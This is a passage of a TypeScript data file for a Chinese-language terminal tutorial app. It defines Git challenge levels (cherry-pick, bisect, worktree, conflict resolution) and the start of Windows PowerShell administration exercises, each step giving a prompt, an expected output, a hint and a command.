    { id: "branch-feat", title: "创建 feature-v2", prompt: "在 develop 基础上再开一个功能分支 feature-v2。", check: "git branch 里同时有 develop 和 feature-v2", hint: "git branch feature-v2", command: "git branch feature-v2", action: "git-branch" },
    { id: "switch-feat", title: "切换到 feature-v2", prompt: "切到 feature-v2，开始在这个功能分支上开发。", check: "终端提示 Switched to branch 'feature-v2'", hint: "git switch feature-v2", command: "git switch feature-v2", action: "git-switch" },
  ]},
  { id: 13, title: "Cherry-pick", subtitle: "从其他分支「摘取」单个提交。", difficulty: 4, icon: "🍒", steps: [
    { id: "seed-branch", title: "先准备一个功能分支", prompt: "下面要从别的分支摘一个提交过来，先把分支造出来：初始化、提交一次、新建 feature-v2 并切过去。", check: "终端提示 Switched to branch 'feature-v2'", hint: "git init → git add . → git commit -m \"initial commit\" → git branch feature-v2 → git switch feature-v2", command: "git switch feature-v2", action: "git-switch" },
    { id: "edit-feat", title: "在 feature-v2 上修改", prompt: "在 feature-v2 上改点东西，准备做成一个提交。", check: "终端提示 app.js modified in the working tree", hint: "git edit app.js", command: "git edit app.js", action: "git-edit" },
    { id: "commit-feat", title: "提交修改", prompt: "暂存并提交这次修改，提交信息写「new feature」。", check: "终端打印 [feature-v2 xxxxxxx] new feature", hint: 'git add . → git commit -m "new feature"', command: 'git commit -m "new feature"', action: "git-commit" },
    { id: "switch-main2", title: "切回 main", prompt: "切回 main —— 这次不合并整个分支，只挑一个提交过去。", check: "终端提示 Switched to branch 'main'", hint: "git switch main", command: "git switch main", action: "git-switch-main" },
    { id: "cherry", title: "Cherry-pick 提交", prompt: "把 feature-v2 上的那个提交摘到 main 上（cherry-pick）。", check: "终端打印一条 cherry-picked change 提交", hint: "git cherry-pick HEAD", command: "git cherry-pick HEAD", action: "git-cherry-pick" },
  ]},
  { id: 14, title: "Git blame", subtitle: "查看每行代码是谁在什么时候修改的。", difficulty: 3, icon: "🔍", steps: [
    { id: "seed-history", title: "先有提交，才查得到记录", prompt: "blame 查的是历史改动，先初始化仓库并提交两次改动。", check: "git log 能列出两条提交", hint: "git init → git add . → git commit -m \"initial commit\" → git edit app.js → git add . → git commit -m \"tweak one line\"", command: "git commit", action: "git-commit" },
    { id: "blame", title: "查看修改记录", prompt: "逐行查看 app.js：每一行最后是谁改的、由哪个提交改的。", check: "每行前面是提交哈希、作者、日期，后面是代码内容", hint: "git blame app.js", command: "git blame app.js", action: "git-blame" },
    { id: "log-file", title: "查看文件历史", prompt: "只看这个文件的提交历史，弄清它经历过哪些改动。", check: "列出的提交记录都涉及 app.js", hint: "git log -- app.js", command: "git log -- app.js", action: "git-log" },
  ]},

  // ── Phase 3: 高级 (15-22) ──
  { id: 15, title: "Git reflog", subtitle: "后悔药的后悔药 —— reflog 记录了所有 HEAD 移动。", difficulty: 4, icon: "📋", steps: [
    { id: "reflog", title: "查看引用日志", prompt: "查看 HEAD 的每一次移动记录 —— 误删提交后靠它找回，但它只在本机、有保存期限。", check: "列出 HEAD@{0}、HEAD@{1} 等历史位置和对应操作", hint: "git reflog", command: "git reflog", action: "git-reflog" },
    { id: "reset-reflog", title: "通过 reflog 恢复", prompt: "用软重置把 HEAD 移回上一个位置，恢复刚才的状态。", check: "git reflog 顶部新增一条 reset 记录", hint: "git reset --soft HEAD~1", command: "git reset --soft HEAD~1", action: "git-reset" },
  ]},
  { id: 16, title: "Git 配置", subtitle: "git config 设置用户信息、编辑器、别名。", difficulty: 2, icon: "⚙", steps: [
    { id: "config-user", title: "查看用户配置", prompt: "查看当前 Git 配置：提交时用什么身份、用什么编辑器。", check: "输出 user.name、user.email、core.editor 等配置项", hint: "git config --list", command: "git config --list", action: "git-config" },
    { id: "config-alias", title: "设置别名", prompt: "设置别名 st 代表 status，以后少敲几个字。", check: "git config --list 里多出 alias.st=status", hint: 'git config alias.st "status"', command: 'git config alias.st "status"', action: "git-config" },
  ]},
  { id: 17, title: "冲突解决", subtitle: "合并冲突是协作的必修课 —— 手动解决后提交。", difficulty: 5, icon: "⚔", steps: [
    { id: "seed-feature", title: "造一个会打架的功能分支", prompt: "新建 feature-v2 并切过去，改 app.js 后提交（信息写\"new feature\"）。", check: "终端打印 [feature-v2 xxxxxxx] new feature", hint: "git branch feature-v2 → git switch feature-v2 → git edit app.js → git add . → git commit -m \"new feature\"", command: "git commit", action: "git-commit" },
    { id: "seed-main", title: "在主线改同一处代码", prompt: "切回 main，也改 app.js 并提交（信息写\"main branch change\"）—— 两边都动同一个文件，冲突就是这么来的。", check: "终端打印 [main xxxxxxx] main branch change", hint: "git switch main → git edit app.js → git add . → git commit -m \"main branch change\"", command: "git commit", action: "git-commit" },
    { id: "merge-conflict", title: "尝试合并（模拟冲突）", prompt: "尝试合并 feature-v2 —— 两个分支改了同一处，这次会真的撞上冲突。", check: "终端报 CONFLICT (content)，提示需要手动解决", hint: "git merge feature-v2", command: "git merge feature-v2", action: "git-merge" },
    { id: "edit-resolve", title: "编辑解决冲突", prompt: "打开 app.js 手动解决冲突（教学模拟的编辑命令）。", check: "终端提示 app.js modified in the working tree", hint: "git edit app.js", command: "git edit app.js", action: "git-edit" },
    { id: "commit-resolve", title: "提交解决方案", prompt: "暂存解决后的文件并提交，信息写「resolve conflict」，这次合并才算收尾。", check: "终端打印 [main xxxxxxx] resolve conflict", hint: 'git add . → git commit -m "resolve conflict"', command: 'git commit -m "resolve conflict"', action: "git-commit" },
  ]},
  { id: 18, title: "Git bisect", subtitle: "二分查找 bug —— 用最少的提交定位问题。", difficulty: 4, icon: "🔎", steps: [
    { id: "bisect-start", title: "开始二分查找", prompt: "开启二分查找模式，准备用最少的测试次数定位 bug。", check: "终端提示 status: waiting for both good and bad commits", hint: "git bisect start", command: "git bisect start", action: "git-bisect" },
    { id: "bisect-bad", title: "标记当前有 bug", prompt: "把当前这个有问题的提交标成 bad。", check: "终端提示还缺一个 good 提交", hint: "git bisect bad", command: "git bisect bad", action: "git-bisect" },
    { id: "bisect-good", title: "标记正常的提交", prompt: "把确定正常的那个提交标成 good，让 Git 把范围对半缩小。", check: "Git 报出还剩多少提交要测，并给出下一个待测提交", hint: "git bisect good HEAD~3", command: "git bisect good HEAD~3", action: "git-bisect" },
    { id: "bisect-reset", title: "结束二分查找", prompt: "找到嫌疑提交后退出 bisect，回到原来的分支。", check: "终端提示 Switched to branch 'main'，HEAD 归位", hint: "git bisect reset", command: "git bisect reset", action: "git-bisect" },
  ]},
  { id: 19, title: "Git clone", subtitle: "从远程仓库克隆一份完整的项目副本。", difficulty: 2, icon: "📋", steps: [
    { id: "clone", title: "克隆仓库", prompt: "远程仓库地址是 https://example.com/demo.git。用 git clone 把它克隆到本地 my-project 目录，拿到一份完整副本。", check: "终端显示 Cloning into 'my-project'... 和 Receiving objects 100%", hint: "git clone https://example.com/demo.git my-project", command: "git clone https://example.com/demo.git my-project", action: "git-clone" },
    { id: "clone-status", title: "确认克隆结果", prompt: "看看克隆下来的仓库状态，确认内容完整。", check: "On branch main，工作区文件都在", hint: "git status", command: "git status", action: "git-status" },
  ]},
  { id: 20, title: "Git worktree", subtitle: "同时在多个分支上工作，不用来回切换。", difficulty: 4, icon: "🌳", steps: [
    { id: "seed-branch", title: "先有分支，才谈得上多目录并行", prompt: "工作树是把某个分支检出到另一个目录，所以先初始化仓库、提交一次，再建好 feature-v2 分支。", check: "git branch 里出现 feature-v2", hint: "git init → git add . → git commit -m \"initial commit\" → git branch feature-v2", command: "git branch feature-v2", action: "git-branch" },
    { id: "worktree-add", title: "添加工作树", prompt: "新建一个工作树 ../feature-dir 并把 feature-v2 检出到那里 —— 不用切分支就能同时干两件事。", check: "终端提示 Preparing worktree，并检出 feature-v2", hint: "git worktree add ../feature-dir feature-v2", command: "git worktree add ../feature-dir feature-v2", action: "git-worktree" },
    { id: "worktree-list", title: "查看工作树", prompt: "列出所有工作树，确认新目录已经挂上。", check: "列出主工作树和 ../feature-dir 各自所在的分支", hint: "git worktree list", command: "git worktree list", action: "git-worktree" },
  ]},
  { id: 21, title: "Git hooks 概念", subtitle: "提交前自动运行检查 —— pre-commit hook。", difficulty: 4, icon: "🪝", steps: [
    { id: "hook-ls", title: "查看 hooks 目录", prompt: "hooks 脚本都放在仓库的 .git/hooks/ 目录里。用 ls 看看有哪些现成的示例。", check: "列出 pre-commit.sample、pre-push.sample 等文件", hint: "ls .git/hooks/", command: "ls .git/hooks/", action: "ls" },
    { id: "hook-cat", title: "查看示例 hook", prompt: "用 cat 打开 .git/hooks/pre-commit.sample，看看「提交前自动检查」是怎么写的。", check: "输出一段 shell 脚本，以 #!/bin/sh 开头", hint: "cat .git/hooks/pre-commit.sample", command: "cat .git/hooks/pre-commit.sample", action: "cat" },
  ]},
  { id: 22, title: "Git 子模块", subtitle: "在一个仓库中引用另一个仓库。", difficulty: 4, icon: "📦", steps: [
    { id: "submodule-add", title: "添加子模块", prompt: "外部库地址是 https://example.com/lib.git。用 git submodule add 把它加进仓库的 libs/utils —— 子模块是独立仓库，不要把代码复制进来。", check: "终端提示克隆子模块，并记录到 .gitmodules", hint: "git submodule add https://example.com/lib.git libs/utils", command: "git submodule add https://example.com/lib.git libs/utils", action: "git-submodule" },
    { id: "submodule-status", title: "查看子模块状态", prompt: "查看子模块状态，确认它被锁定在某个提交上。", check: "输出一行：提交哈希 + 路径 libs/utils", hint: "git submodule status", command: "git submodule status", action: "git-submodule" },
  ]},

  // ── Phase 4: 专家 (23-29) ──
  { id: 23, title: "Git gc 与优化", subtitle: "清理和压缩仓库数据。", difficulty: 3, icon: "🧹", steps: [
    { id: "gc", title: "垃圾回收", prompt: "执行垃圾回收：把散落的对象打包压缩，仓库更小更快。", check: "终端输出 Counting objects、Compressing objects 都是 100%", hint: "git gc", command: "git gc", action: "git-gc" },
    { id: "count-objects", title: "查看对象数量", prompt: "看当前仓库有多少对象、占用多大空间。", check: "输出 count 和 size 两项统计", hint: "git count-objects -v", command: "git count-objects -v", action: "git-count" },
  ]},
  { id: 24, title: "Git fsck", subtitle: "检查仓库完整性。", difficulty: 3, icon: "🔧", steps: [
    { id: "fsck", title: "检查仓库", prompt: "给仓库做一次完整体检，检查对象有没有损坏。", check: "输出 Checking objects 100% 且 Dangling objects: 0", hint: "git fsck --full", command: "git fsck --full", action: "git-fsck" },
  ]},
  { id: 25, title: "交互式 rebase", subtitle: "重写提交历史：合并、重排、编辑提交。", difficulty: 5, icon: "✏", steps: [
    { id: "rebase-i", title: "交互式变基", prompt: "进入交互式变基模式（教学模拟）：合并、重排、改写最近的提交。", check: "终端提示 Successfully rebased and updated refs/heads/main", hint: "git rebase -i HEAD~3", command: "git rebase -i HEAD~3", action: "git-rebase" },
  ]},
  { id: 26, title: "Git diff 高级", subtitle: "对比不同分支、不同提交之间的差异。", difficulty: 3, icon: "📊", steps: [
    { id: "seed-branches", title: "先造出两个有差异的分支", prompt: "要对比分支差异，先得有差异：初始化 → 在 main 提交 → 新建 feature-v2 并切过去改一次 app.js 再提交。", check: "git branch 里同时有 main 和 feature-v2", hint: "git init → git add . → git commit -m \"initial commit\" → git branch feature-v2 → git switch feature-v2 → git edit app.js → git add . → git commit -m \"new feature\"", command: "git commit", action: "git-commit" },
    { id: "diff-branch", title: "分支间对比", prompt: "对比 main 和 feature-v2 两个分支的差异，看两边各自改了什么。", check: "列出两个分支之间不同的文件和行，带 + / - 标记", hint: "git diff main..feature-v2", command: "git diff main..feature-v2", action: "git-diff" },
    { id: "diff-stat", title: "统计差异", prompt: "用统计模式看差异：哪个文件改了多少行。", check: "每行显示文件名和增删行数统计", hint: "git diff main..feature-v2 --stat", command: "git diff main..feature-v2 --stat", action: "git-diff" },
  ]},
  { id: 27, title: "Git log 高级", subtitle: "自定义 log 格式、时间范围筛选。", difficulty: 3, icon: "📅", steps: [
    { id: "seed-history", title: "先攒出可供筛选的历史", prompt: "日志筛选要先有日志：初始化仓库并提交两次。", check: "git log 能列出两条提交", hint: "git init → git add . → git commit -m \"initial commit\" → git edit app.js → git add . → git commit -m \"second change\"", command: "git commit", action: "git-commit" },
    { id: "log-format", title: "自定义格式", prompt: "自定义日志格式：只留短哈希和提交信息，输出更紧凑。", check: "每行形如 7b82368 init project，不再有 Author 和 Date", hint: 'git log --pretty=format:"%h %s" --graph', command: 'git log --pretty=format:"%h %s" --graph', action: "git-log" },
    { id: "log-since", title: "时间范围筛选", prompt: "只看最近两周的提交，快速了解近期进展。", check: "只列出时间范围内的提交记录", hint: "git log --since='2 weeks ago'", command: "git log --since='2 weeks ago'", action: "git-log" },
  ]},
  { id: 28, title: "Git clean", subtitle: "清理未追踪的文件。", difficulty: 3, icon: "🗑", steps: [
    { id: "clean-n", title: "预览清理", prompt: "先预览：哪些未追踪文件会被删掉（dry-run 不会真的删）。", check: "输出 Would remove 开头的预览列表，文件仍在", hint: "git clean -n", command: "git clean -n", action: "git-clean" },
    { id: "clean-f", title: "执行清理", prompt: "确认清单没问题，真正执行清理。", check: "终端提示 Removing untracked files...，未追踪文件被删掉", hint: "git clean -f", command: "git clean -f", action: "git-clean" },
  ]},
  { id: 29, title: "Git 恢复", subtitle: "用 git restore 替代 checkout 的新语法。", difficulty: 3, icon: "🔄", steps: [
    { id: "seed-broken", title: "先造一个改坏的文件", prompt: "恢复的前提是「被改坏了」：初始化仓库、提交一次，然后改错 app.js 并把它暂存进去。", check: "git status 里 app.js 既在暂存区、又有未暂存改动", hint: "git init → git add . → git commit -m \"initial commit\" → git edit app.js → git add app.js", command: "git add app.js", action: "git-add" },
    { id: "restore-file", title: "恢复文件", prompt: "用新语法把 app.js 恢复到上次提交的样子（restore 正在取代 checkout）。", check: "命令没有输出；再执行 git diff，app.js 的改动已经不见了", hint: "git restore app.js", command: "git restore app.js", action: "git-restore" },
    { id: "restore-staged", title: "取消暂存", prompt: "把 app.js 从暂存区撤出来，但工作区的改动要保留。", check: "命令没有输出；git status 里 app.js 不再是待提交状态", hint: "git restore --staged app.js", command: "git restore --staged app.js", action: "git-restore" },
  ]},

  // ── Phase 5: 终极考核 (30) ──
  { id: 30, title: "终极 Git 考核", subtitle: "📡 完整工作流：从零开始，分支开发，合并推送，打标签发布！", difficulty: 5, icon: "🚒", steps: [
    { id: "boss-init", title: "🚨 初始化并首次提交", prompt: "从零开始：初始化仓库，把这个项目纳入版本控制。", check: "终端提示 Initialized empty Git repository", hint: "git init", command: "git init", action: "git-init" },
    { id: "boss-add", title: "🚨 添加并提交", prompt: "暂存所有文件并完成第一次提交，信息写「initial version」。", check: "终端打印 [main xxxxxxx] initial version", hint: 'git add . → git commit -m "initial version"', command: 'git commit -m "initial version"', action: "git-commit" },
    { id: "boss-branch", title: "🚨 创建发布分支", prompt: "创建发布分支 feature-v2。", check: "git branch 里出现 feature-v2", hint: "git branch feature-v2", command: "git branch feature-v2", action: "git-branch" },
    { id: "boss-switch", title: "🚨 切换并开发", prompt: "切到 feature-v2，准备在新分支上开发。", check: "终端提示 Switched to branch 'feature-v2'", hint: "git switch feature-v2", command: "git switch feature-v2", action: "git-switch" },
    { id: "boss-edit", title: "🟡 修改代码", prompt: "修改 app.js，模拟一次功能开发。", check: "终端提示 app.js modified in the working tree", hint: "git edit app.js", command: "git edit app.js", action: "git-edit" },
    { id: "boss-commit", title: "🟡 提交修改", prompt: "暂存并提交这次功能修改，信息写「new feature」。", check: "终端打印 [feature-v2 xxxxxxx] new feature", hint: 'git add . → git commit -m "new feature"', command: 'git commit -m "new feature"', action: "git-commit" },
    { id: "boss-merge", title: "🟡 合并回主线", prompt: "切回 main，把 feature-v2 合并进主线。", check: "先提示 Switched to branch 'main'，再提示 Merge made by the 'ort' strategy", hint: "git switch main → git merge feature-v2", command: "git merge feature-v2", action: "git-merge" },
    { id: "boss-remote", title: "🟢 配置远程并推送", prompt: "远程仓库地址是 https://example.com/demo.git。先 git remote add 配置 origin，再用 git push -u 把 main 推上去。", check: "终端提示 main -> main，提交同步到远程", hint: "git remote add origin https://example.com/demo.git → git push -u origin main", command: "git push -u origin main", action: "git-push" },
    { id: "boss-tag", title: "🟢 打标签发布", prompt: "给这次发布打上 v2.0 标签。", check: "git tag 里出现 v2.0", hint: "git tag v2.0", command: "git tag v2.0", action: "git-tag" },
  ]},

  // ── Phase 6: 冲突专项 (31-32) ──
  { id: 31, title: "合并后悔药：merge --abort", subtitle: "冲突来了不想合了？abort 一键回到合并前 —— 逃生门必须先学会。", difficulty: 4, icon: "↩", steps: [
    { id: "seed-feature", title: "造一个会打架的功能分支", prompt: "新建 feature-v2 并切过去，改 app.js 后提交（信息写\"new feature\"）。", check: "终端打印 [feature-v2 xxxxxxx] new feature", hint: "git branch feature-v2 → git switch feature-v2 → git edit app.js → git add . → git commit -m \"new feature\"", command: "git commit", action: "git-commit" },
    { id: "seed-main", title: "在主线改同一处代码", prompt: "切回 main，也改 app.js 并提交（信息写\"main branch change\"）—— 两边都动同一个文件，冲突就是这么来的。", check: "终端打印 [main xxxxxxx] main branch change", hint: "git switch main → git edit app.js → git add . → git commit -m \"main branch change\"", command: "git commit", action: "git-commit" },
    { id: "merge-conflict", title: "尝试合并，亲眼看到冲突", prompt: "尝试合并 feature-v2 —— 两边改了同一处，这次会真的撞上冲突。", check: "终端报 CONFLICT (content)，提示需要手动解决", hint: "git merge feature-v2", command: "git merge feature-v2", action: "git-merge" },
    { id: "see-status", title: "用 status 看清现场", prompt: "合并到一半卡住了，先看 Git 怎么描述这个局面。", check: "输出里有 You have unmerged paths 和 both modified: app.js", hint: "git status", command: "git status", action: "git-status" },
    { id: "abort", title: "放弃这次合并", prompt: "这次决定不合了：用 --abort 把一切拉回合并前，工作区、分支指针全部还原。", check: "命令静默（真机 abort 成功时也不打印）", hint: "git merge --abort", command: "git merge --abort", action: "git-merge-abort" },
    { id: "verify", title: "确认回到了干净状态", prompt: "看一眼提交历史：合并没有发生，main 还停在原来的提交上。", check: "git log 里没有 Merge branch 提交，最后一条还是 main branch change", hint: "git log --oneline", command: "git log --oneline", action: "git-log" },
  ]},
  { id: 32, title: "rebase 也会撞冲突", subtitle: "变基不是免死金牌：撞上冲突就 --continue 收尾，流程和 merge 一套。", difficulty: 5, icon: "⑂", steps: [
    { id: "seed-feature", title: "先让两边都动 app.js", prompt: "新建 feature-v2 并切过去，改 app.js 后提交（信息写\"new feature\"）。", check: "终端打印 [feature-v2 xxxxxxx] new feature", hint: "git branch feature-v2 → git switch feature-v2 → git edit app.js → git add . → git commit -m \"new feature\"", command: "git commit", action: "git-commit" },
    { id: "seed-main", title: "主线上也改同一处", prompt: "切回 main，改 app.js 并提交（信息写\"main branch change\"）。", check: "终端打印 [main xxxxxxx] main branch change", hint: "git switch main → git edit app.js → git add . → git commit -m \"main branch change\"", command: "git commit", action: "git-commit" },
    { id: "switch-feat", title: "回到功能分支", prompt: "变基是把「我这条分支的提交」搬到 main 之上 —— 所以先站在 feature-v2 上。", check: "终端提示 Switched to branch 'feature-v2'", hint: "git switch feature-v2", command: "git switch feature-v2", action: "git-switch" },
    { id: "rebase-conflict", title: "变基，撞上冲突", prompt: "把 feature-v2 变基到 main 之上 —— 两边改过同一个文件，这次会撞上冲突。", check: "终端报 CONFLICT (content) 和 could not apply，并提示可以 --continue 或 --abort", hint: "git rebase main", command: "git rebase main", action: "git-conflict" },
    { id: "edit-resolve", title: "改好冲突文件", prompt: "打开 app.js 手动解决冲突（教学模拟的编辑命令）。", check: "终端提示 app.js modified in the working tree", hint: "git edit app.js", command: "git edit app.js", action: "git-edit" },
    { id: "stage-resolve", title: "标记冲突已解决", prompt: "把解决后的文件 add 进去，告诉 Git「这个文件的冲突处理完了」。", check: "命令没有输出；git status 会显示 All conflicts fixed but you are still merging", hint: "git add app.js", command: "git add app.js", action: "git-add" },
    { id: "continue", title: "收尾这次变基", prompt: "冲突全部解决，用 --continue 让变基走完最后一步。", check: "终端提示 Successfully rebased and updated refs/heads/feature-v2", hint: "git rebase --continue", command: "git rebase --continue", action: "git-rebase" },
  ]},
];

// ─── Challenge Levels: Windows (30) ──────────────────────────

const windowsLevels: ChallengeLevel[] = [
  // ── Phase 1: 基础 (1-8) ──
  { id: 1, title: "PowerShell 导航", subtitle: "熟悉盘符、路径和文件列表。", difficulty: 1, icon: "⊞", steps: [
    { id: "location", title: "查看当前位置", prompt: "接手一台机器，先搞清楚自己站在哪个目录里。", check: "终端回一行 C:\\OpsLab\\Training", hint: "Get-Location 或 pwd", command: "Get-Location", action: "win-location" },
    { id: "list", title: "列出目录", prompt: "看看这个目录里有什么：目录、文件、大小、修改时间。", check: "表格里有 Logs 目录、readme.txt、config.json", hint: "Get-ChildItem", command: "Get-ChildItem", action: "win-list" },
    { id: "cd", title: "进入 Logs", prompt: "切到 Logs 子目录，后面的日志排查都在这里做。", check: "命令静默无输出（真机 cd 也不打印）；再跑 Get-Location 显示 C:\\OpsLab\\Training\\Logs", hint: "cd Logs", command: "cd Logs", action: "win-cd" },
  ]},
  { id: 2, title: "文件管理", subtitle: "用 PowerShell 完成创建、复制和清理。", difficulty: 2, icon: "□", steps: [
    { id: "new", title: "新建文件", prompt: "在当前目录创建一个空文件 notes.txt。", check: "终端打印出新建文件的表格，Name 列是 notes.txt、Length 是 0", hint: "New-Item -Name notes.txt -ItemType File", command: "New-Item -Name notes.txt -ItemType File", action: "win-new" },
    { id: "copy", title: "复制备份", prompt: "把 notes.txt 复制一份叫 notes.bak（复制不会删原文件）。", check: "命令静默；Get-ChildItem 里多出 notes.bak", hint: "Copy-Item notes.txt notes.bak", command: "Copy-Item notes.txt notes.bak", action: "win-copy" },
    { id: "content", title: "读取内容", prompt: "当前目录下有一份 readme.txt。用 Get-Content 读出它的内容，看看里面写了什么。", check: "打印出 Windows operations training log 和 Status: Ready", hint: "Get-Content readme.txt", command: "Get-Content readme.txt", action: "win-content" },
    { id: "remove", title: "删除文件", prompt: "删掉刚才复制出来的 notes.bak，收拾干净。", check: "命令静默；Get-ChildItem 里不再有 notes.bak", hint: "Remove-Item notes.bak", command: "Remove-Item notes.bak", action: "win-remove" },
  ]},
  { id: 3, title: "服务诊断", subtitle: "找到停止的服务并恢复它。", difficulty: 3, icon: "⚙", steps: [
    { id: "services", title: "查看服务", prompt: "先做体检：列出所有服务，找出哪个是停着的。", check: "Status / Name / DisplayName 三列表格：nginx / W32Time / wuauserv 是 Stopped，sshd 是 Running", hint: "Get-Service", command: "Get-Service", action: "win-services" },
    { id: "start", title: "启动时间服务", prompt: "把停掉的 Windows 时间服务 W32Time 启动起来。", check: "命令静默无输出（PowerShell 启动服务成功时不打印任何东西）", hint: "Start-Service W32Time", command: "Start-Service W32Time", action: "win-start" },
    { id: "check", title: "再次确认", prompt: "再查一次 W32Time，确认它真的变成 Running 了。", check: "表格里一行：Status 是 Running，Name 是 W32Time，DisplayName 是 Windows Time", hint: "Get-Service W32Time", command: "Get-Service W32Time", action: "win-services" },
  ]},
  { id: 4, title: "进程与压缩", subtitle: "查看进程，打包日志，完成一次运维交接。", difficulty: 4, icon: "▦", steps: [
    { id: "process", title: "查看进程", prompt: "看当前有哪些进程，各自占了多少 CPU。", check: "五行进程，带 Handles / CPU(s) / Id / ProcessName", hint: "Get-Process", command: "Get-Process", action: "win-process" },
    { id: "archive", title: "压缩日志", prompt: "把 Logs 目录压缩成 logs.zip，方便交给下一班。", check: "命令静默（真机 Compress-Archive 也不打印）；时间线提示日志已经归档成 logs.zip", hint: "Compress-Archive Logs logs.zip", command: "Compress-Archive Logs logs.zip", action: "win-archive" },
    { id: "expand", title: "验证归档", prompt: "把 logs.zip 解压到 restored 目录，验证压缩包没坏。", check: "命令静默；时间线提示解压成功，说明压缩包没坏", hint: "Expand-Archive logs.zip restored", command: "Expand-Archive logs.zip restored", action: "win-expand" },
  ]},
  { id: 5, title: "环境变量", subtitle: "读写 PowerShell 环境变量。", difficulty: 2, icon: "🔧", steps: [
    { id: "env-path", title: "查看 PATH", prompt: "看 PATH 环境变量：系统会去哪些目录找可执行程序。", check: "回一行 C:\\Windows\\system32;C:\\Windows;C:\\OpsLab", hint: "$env:PATH", command: "$env:PATH", action: "win-env" },
    { id: "env-user", title: "查看用户名", prompt: "看当前登录的用户名是谁。", check: "回一行 Student", hint: "$env:USERNAME", command: "$env:USERNAME", action: "win-env" },
    { id: "env-list", title: "列出所有环境变量", prompt: "把所有环境变量一次列出来。", check: "表格里有 PATH、USERNAME、COMPUTERNAME、OS、OPS_LAB", hint: "Get-ChildItem env:", command: "Get-ChildItem env:", action: "win-env-list" },
    { id: "env-set", title: "设置环境变量", prompt: "自己定义一个环境变量 OPS_LAB=training。", check: "命令静默；再读 $env:OPS_LAB 能拿到 training", hint: "$env:OPS_LAB = 'training'", command: "$env:OPS_LAB = 'training'", action: "win-env-set" },
  ]},
  { id: 6, title: "网络诊断", subtitle: "用 PowerShell 检查网络连通性。", difficulty: 3, icon: "🌐", steps: [
    { id: "ping", title: "测试连通性", prompt: "测本机网络协议栈通不通（PowerShell 版的 ping）。", check: "四行回包，IPV4Address 都是 127.0.0.1", hint: "Test-Connection localhost", command: "Test-Connection localhost", action: "win-ping" },
    { id: "ipconfig", title: "查看 IP 配置", prompt: "看网卡的 IP、网关、DNS。", check: "InterfaceAlias 是 Ethernet0，IPv4Address 是 192.168.1.100", hint: "Get-NetIPConfiguration", command: "Get-NetIPConfiguration", action: "win-ipconfig" },
    { id: "netstat", title: "查看端口", prompt: "看本机正在监听哪些端口，谁在监听。", check: "四行 Listen 端口：80 / 443 / 3389 / 5985", hint: "Get-NetTCPConnection -State Listen", command: "Get-NetTCPConnection -State Listen", action: "win-netstat" },
  ]},
  { id: 7, title: "系统信息", subtitle: "了解 Windows 系统状态。", difficulty: 3, icon: "📊", steps: [
    { id: "computer", title: "获取计算机信息", prompt: "接手一台机器，先看它的主机名和系统版本。", check: "WindowsHostName 是 OPS-LAB，WindowsVersion 是 10.0.20348", hint: "Get-ComputerInfo", command: "Get-ComputerInfo", action: "win-computer" },
    { id: "volume", title: "查看磁盘卷", prompt: "看磁盘卷和剩余空间。", check: "C 盘和 D 盘两行，HealthStatus 都是 Valid", hint: "Get-Volume", command: "Get-Volume", action: "win-volume" },
    { id: "hotfix", title: "查看补丁", prompt: "看这台机器已经装了哪些补丁。", check: "两行：KB5034441 和 KB5034231，带安装日期", hint: "Get-HotFix", command: "Get-HotFix", action: "win-hotfix" },
  ]},
  { id: 8, title: "计划任务", subtitle: "管理 Windows 自动化任务。", difficulty: 4, icon: "⏰", steps: [
    { id: "task-list", title: "查看计划任务", prompt: "看系统里有哪些计划任务，各自什么状态。", check: "四行任务：CleanMGR / ScheduledDefrag / Automatic App Update / BackupTask", hint: "Get-ScheduledTask", command: "Get-ScheduledTask", action: "win-task-list" },
    { id: "task-run", title: "手动运行任务", prompt: "手动触发一个计划任务，不用等它到点。", check: "命令静默（Start-ScheduledTask 成功时不打印任何东西）", hint: "Start-ScheduledTask -TaskName 'CleanMGR'", command: "Start-ScheduledTask -TaskName 'CleanMGR'", action: "win-task-run" },
    { id: "event-log", title: "查看事件日志", prompt: "看系统事件日志，为后面排查做准备。", check: "三行事件，EntryType 分别是 Information / Warning / Error", hint: "Get-EventLog -LogName System -Newest 5", command: "Get-EventLog -LogName System -Newest 5", action: "win-eventlog" },
  ]},

  // ── Phase 2: 进阶 (9-16) ──
  { id: 9, title: "事件日志深入", subtitle: "Get-WinEvent 筛选和分析 Windows 事件。", difficulty: 4, icon: "📋", steps: [
    { id: "winevent", title: "查看最近事件", prompt: "用新版 cmdlet 读最近的事件。", check: "表里有 Information / Warning / Error 三条，Id 是 1074 / 1531 / 7034", hint: "Get-WinEvent -MaxEvents 10", command: "Get-WinEvent -MaxEvents 10", action: "win-eventlog" },
    { id: "winevent-error", title: "筛选错误事件", prompt: "用 FilterHashtable 只筛 Level=2（错误）的事件。", check: "只剩一行 Error：The W32Time service terminated unexpectedly", hint: "Get-WinEvent -FilterHashtable @{Level=2}", command: "Get-WinEvent -FilterHashtable @{Level=2}", action: "win-eventlog" },
  ]},
  { id: 10, title: "文件系统高级", subtitle: "ACL 权限、文件属性、加密。", difficulty: 4, icon: "🔒", steps: [
    { id: "acl", title: "查看文件权限", prompt: "看当前目录 readme.txt 的访问控制表（ACL）：哪些账号能读、能写。", check: "Access 列里有 Administrators、SYSTEM、Student 三组权限，Student 是 ReadAndExecute, Write", hint: "Get-Acl readme.txt", command: "Get-Acl readme.txt", action: "win-acl" },
    { id: "attrib", title: "查看文件属性", prompt: "还是当前目录的 readme.txt：用管道只取它的 Attributes 属性，别被一堆列淹没。", check: "回一行 Archive（普通文档文件的属性）", hint: "Get-Item readme.txt | Select-Object Attributes", command: "Get-Item readme.txt | Select-Object Attributes", action: "win-attrib" },
  ]},
  { id: 11, title: "注册表查询", subtitle: "reg query 查看 Windows 注册表。", difficulty: 4, icon: "🗄", steps: [
    { id: "reg-os", title: "查看 OS 版本", prompt: "系统版本信息存在注册表键 HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion 里。用 reg query 把 ProductName 和 CurrentBuild 读出来。", check: "键值里 ProductName 是 Windows Server 2022 Datacenter，CurrentBuild 是 20348", hint: 'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion"', command: 'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion"', action: "win-reg" },
